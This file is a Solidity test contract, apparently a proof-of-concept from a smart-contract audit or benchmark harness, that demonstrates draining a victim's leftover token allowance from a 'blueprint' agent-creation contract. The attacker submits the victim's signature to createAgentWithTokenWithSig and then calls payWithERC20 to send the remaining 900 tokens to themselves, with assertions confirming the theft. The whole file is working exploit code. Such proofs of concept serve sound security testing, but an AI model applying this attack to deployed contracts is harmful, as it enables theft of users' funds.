// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_406_L04_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    address private victim;
    address private attacker;
    bytes32 private proj;

    function _setup() private {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xB0B);

        mockToken.mint(victim, 1000e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function _attack() private {
        proj = keccak256("exploit-project");
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            proj, proposal, address(0), url, address(mockToken), sig
        );

        uint256 remaining = mockToken.allowance(victim, address(blueprint));
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), remaining, victim, attacker);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _setup();
        _attack();

        assertEq(mockToken.balanceOf(attacker), 900e18, "attacker did not capture residual allowance");
        assertEq(mockToken.balanceOf(victim), 0, "victim still holds tokens");
    }
}
